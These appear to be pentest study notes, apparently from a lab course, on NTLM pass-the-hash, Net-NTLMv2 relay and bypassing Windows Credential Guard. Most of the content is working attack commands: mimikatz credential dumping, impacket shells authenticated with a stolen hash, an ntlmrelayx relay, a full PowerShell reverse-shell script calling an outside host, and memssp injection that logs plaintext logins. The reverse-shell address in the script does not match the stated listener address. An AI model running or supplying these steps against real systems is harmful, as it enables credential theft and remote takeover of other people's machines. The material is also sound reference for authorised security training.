## 🔐 NTLM Pass-the-Hash (PtH) — Pentest Notes

### 🎯 Objective
Leverage an NTLM hash (without cracking) to:
1. Access a remote SMB share
2. Obtain an interactive shell via Impacket tools

---

### 📘 Background

- **NTLM hashes are static & unsalted** → reusable across machines
- **Pass-the-Hash (PtH)** allows authentication using just the hash, no plaintext password needed
- Works across protocols: SMB, RDP, WinRM, WMI, etc.
- Useful when:
  - Password is strong or uncrackable
  - Machines share local account creds (common in enterprise)

---

### 🧪 Setup Scenario

- ✅ Access to FILES01 as user `gunther` (via RDP)
- 🔍 Goal: Access SMB share on FILES02 using Administrator's NTLM hash
- 🛠 Assumption: Local Administrator accounts have the same password on both machines

---

### 🔓 Step 1: Extract NTLM Hash via Mimikatz

```powershell
# On FILES01
cd C:\tools
.\mimikatz.exe

# In mimikatz:
privilege::debug
token::elevate
lsadump::sam
```

Sample output:
```
User : Administrator
Hash NTLM: 7a38310ea6f0027ee955abed1762964b
```

---

### 📂 Step 2: Access SMB Share with smbclient

```bash
smbclient \\\\192.168.50.212\\secrets -U Administrator \
--pw-nt-hash 7a38310ea6f0027ee955abed1762964b
```

Commands inside `smbclient`:
```bash
smb: \> dir
smb: \> get secrets.txt
```

✅ Successfully downloaded file using only NTLM hash — no password needed!

---

### 🖥️ Step 3: Remote Shell with Impacket `psexec.py`

```bash
impacket-psexec -hashes 00000000000000000000000000000000:7a38310ea6f0027ee955abed1762964b \
Administrator@192.168.50.212
```

✅ Result:
```text
C:\Windows\system32> whoami
nt authority\system
```

📌 Note: `psexec` always gives SYSTEM-level shell.

---

### 🧑‍💼 Step 4: Alternate Shell as Administrator via `wmiexec.py`

```bash
impacket-wmiexec -hashes 00000000000000000000000000000000:7a38310ea6f0027ee955abed1762964b \
Administrator@192.168.50.212
```

✅ Result:
```text
C:\> whoami
files02\administrator
```

---

### 🔍 Summary

| Tool                | Use Case |
|---------------------|----------|
| `smbclient`         | Read/write SMB shares with NTLM hash |
| `impacket-psexec`   | SYSTEM shell with NTLM hash |
| `impacket-wmiexec`  | User shell with NTLM hash |

---

### 🧠 Key Notes

- Works best when:
  - Local accounts are reused across machines
  - Hashes are extracted from LSASS/SAM
- Impacket syntax:
  - `-hashes LM:NTHash`
  - Use `000...0:NTHash` if LM is unknown or unused
- PtH works without needing to crack anything

---

### 🛠 Tools Used

| Tool          | Function |
|---------------|----------|
| `Mimikatz`    | Extract NTLM hash |
| `smbclient`   | Connect to SMB with hash |
| `impacket-psexec` | SYSTEM-level shell via SMB |
| `impacket-wmiexec` | Admin shell via WMI |

---

### 🚨 Real-World Use

- PtH is widely used in:
  - Lateral movement
  - Post-exploitation
  - Pivoting between systems
- Target systems must **not block NTLM auth**, and UAC remote restrictions must be bypassed (use `Administrator` account)

---

Let me know if you want a `.md` download of this, or a bundled version with previous NTLM cracking steps!


## 🔁 Net-NTLMv2 Relay Attack (Pentest Notes)

### 🎯 Objective
Relay a captured **Net-NTLMv2 authentication attempt** from an unprivileged user on **FILES01** to another host (**FILES02**) where that user is a **local admin**, gaining **code execution via SMB**.

---

### 🧠 What is a Net-NTLMv2 Relay Attack?

- A **man-in-the-middle** attack using **SMB authentication forwarding**
- Instead of cracking the captured Net-NTLMv2 hash, we **relay it** to another target
- If:
  - The user exists on the target host
  - Has sufficient privileges
  → we get **authenticated session or command execution**

---

### 📋 Pre-conditions

| Requirement             | Details                                 |
|-------------------------|-----------------------------------------|
| Responder or ntlmrelayx | SMB listener that relays authentication |
| Attacker-controlled IP  | Kali (e.g., 192.168.119.2)              |
| Victim                  | FILES01 (192.168.50.211)                |
| Target for relay        | FILES02 (192.168.50.212)                |
| User                    | `files02admin` (admin on FILES02)       |
| Tool                    | `impacket-ntlmrelayx`                   |
| Listener                | Netcat on port `8080` for reverse shell |

---

### 🧰 Step-by-Step Attack

#### 1. 🎯 Launch `ntlmrelayx` to Target FILES02

```bash
impacket-ntlmrelayx --no-http-server -smb2support -t 192.168.50.212 \
-c "powershell -enc JABjAGwAaQBlAG4AdA..." 
```

powershell_reverse_shell.ps1
```
$client = New-Object System.Net.Sockets.TCPClient('10.10.10.10',80);$stream = $client.GetStream();[byte[]]$bytes = 0..65535\|%{0};while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0){;$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0, $i);$sendback = (iex ". { $data } 2>&1" \| Out-String ); $sendback2 = $sendback + 'PS ' + (pwd).Path + '> ';$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close()|
```

📌 `-c`: Runs the base64-encoded reverse shell payload to Kali (`192.168.119.2:8080`)

---

#### 2. 📞 Start Netcat Listener for Reverse Shell

```bash
nc -nvlp 8080
```

---

#### 3. 🧠 Simulate User Authentication via SMB (Bind Shell)

In another terminal:
```bash
nc 192.168.50.211 5555  # Bind shell on FILES01
```

Then:
```cmd
whoami
# Output: files01\files02admin

dir \\192.168.119.2\test
```

📌 This causes Windows to attempt SMB auth to attacker’s machine.

---

### ✅ Result: Relay Attack Success

In `ntlmrelayx` output:
```
[*] Authenticating against smb://192.168.50.212 as FILES01/FILES02ADMIN SUCCEED
[*] Executed specified command on host: 192.168.50.212
```

In Netcat listener:
```
connect to [192.168.119.2] from [192.168.50.212]
whoami
nt authority\system
```

🧨 SYSTEM-level reverse shell from FILES02 achieved!

---

### 🔐 UAC Restriction Warning

| UAC Enabled | Effect |
|-------------|--------|
| ✅          | Relay attack may **fail** if not `Administrator` |
| ❌          | Works if relayed user is **local admin** |

**Workaround**: Use `Administrator` account or disable UAC restrictions.

---

### 📌 Tools Recap

| Tool               | Purpose                                |
|--------------------|----------------------------------------|
| `ntlmrelayx`       | Relays Net-NTLMv2 auth to another host |
| `nc`               | Catch reverse shell                    |
| `bind shell`       | Allows triggering outbound SMB request |
| `PowerShell -enc`  | Executes reverse shell payload         |

---

### 🧠 Key Takeaways

- Relay attacks require no password, just **SMB auth from a victim**
- **ntlmrelayx** makes relaying Net-NTLMv2 trivial
- UAC restrictions must be considered when **not using built-in Administrator**
- Cracking the hash is optional — relaying it is often faster and more reliable
- This works even in **non-AD environments**, making it valuable in many pentests

---

Let me know if you'd like this note integrated with previous NTLMv2 cracking or converted into a `.md` file for your vault.


## 🛡️ 16.3.5 - Windows Credential Guard

### 🔐 What is Credential Guard?
Credential Guard is a Microsoft security feature that:
- Uses **Virtualization-Based Security (VBS)**.
- Isolates sensitive credential material in **VTL1** (Virtual Trust Level 1).
- Prevents attackers (even SYSTEM users) from dumping domain credentials from `lsass.exe`.

---

### 🔎 How LSASS and Credential Storage Work

| Account Type     | Stored In             | Dumpable Without CG | Dumpable With CG |
|------------------|------------------------|----------------------|-------------------|
| Local Account     | SAM / LSASS (VTL0)     | ✅ Yes                | ✅ Yes             |
| Domain Account    | LSASS (VTL0 → VTL1)    | ✅ Yes (via Mimikatz) | ❌ No (LSAISO.exe) |

- Domain creds are stored in **LSAISO.exe**, a trustlet inaccessible to normal processes.

---

### 🧰 Credential Dumping: Without Credential Guard

1. RDP into system as **domain user** (e.g., `CORP\Administrator`).
2. Logout.
3. RDP in as **local admin** (e.g., `offsec`).
4. Run:
    ```
    privilege::debug
    sekurlsa::logonpasswords
    ```
5. ✅ Grab NTLM hashes, pass them via `impacket-wmiexec` or crack offline.

---

### 🚫 Credential Guard: What Happens

- Mimikatz output shows:
    ```
    * LSA Isolated Data: NtlmHash
    * Encrypted : <gibberish>
    ```
- ❌ NTLM hashes of domain accounts are **inaccessible**.
- ✅ Local user credentials are still dumpable.

---

### 💉 Bypassing Credential Guard with SSP Injection

> Injecting a malicious **Security Support Provider (SSP)** to catch **plaintext creds at login**

#### 📌 SSP Recap
- SSP = DLL loaded by `lsass.exe` to handle authentication.
- Registered via:
  - `AddSecurityPackage` API
  - Registry key: `HKLM\SYSTEM\CurrentControlSet\Control\Lsa\Security Packages`
- SSPs receive **plaintext credentials** during login.

#### 🛠️ Mimikatz SSP Injection (memssp)

```powershell
privilege::debug
misc::memssp
```

- Injects a malicious in-memory SSP into `lsass.exe`
- Dumps creds to: `C:\Windows\System32\mimilsa.log`

#### 🐚 Example Log Output

```text
[00000000:00af2311] CORP\Administrator  QWERTY123!@#
[00000000:00b1dd77] CLIENTWK245\offsec  lab
```

---

### ✅ Attack Flow (With Credential Guard Enabled)

1. RDP as **local admin**.
2. Run `misc::memssp` in Mimikatz.
3. Wait for (or force) a domain login (e.g., `CORP\Administrator`).
4. RDP back in as **local admin**.
5. Check log:
    ```powershell
    type C:\Windows\System32\mimilsa.log
    ```

---

### 🧠 Summary

| Scenario                                | Method                                |
|----------------------------------------|---------------------------------------|
| Dump domain creds (no CG)              | `sekurlsa::logonpasswords`            |
| Dump domain creds (with CG)            | ❌ Not possible                        |
| Capture plaintext creds w/ CG enabled  | `misc::memssp` (wait for login)       |
| Local account hash (any case)          | ✅ Dumpable always                     |

---

### 💡 Pro Tip
Use `misc::memssp` preemptively when enumerating boxes — just in case a privileged user logs in later.

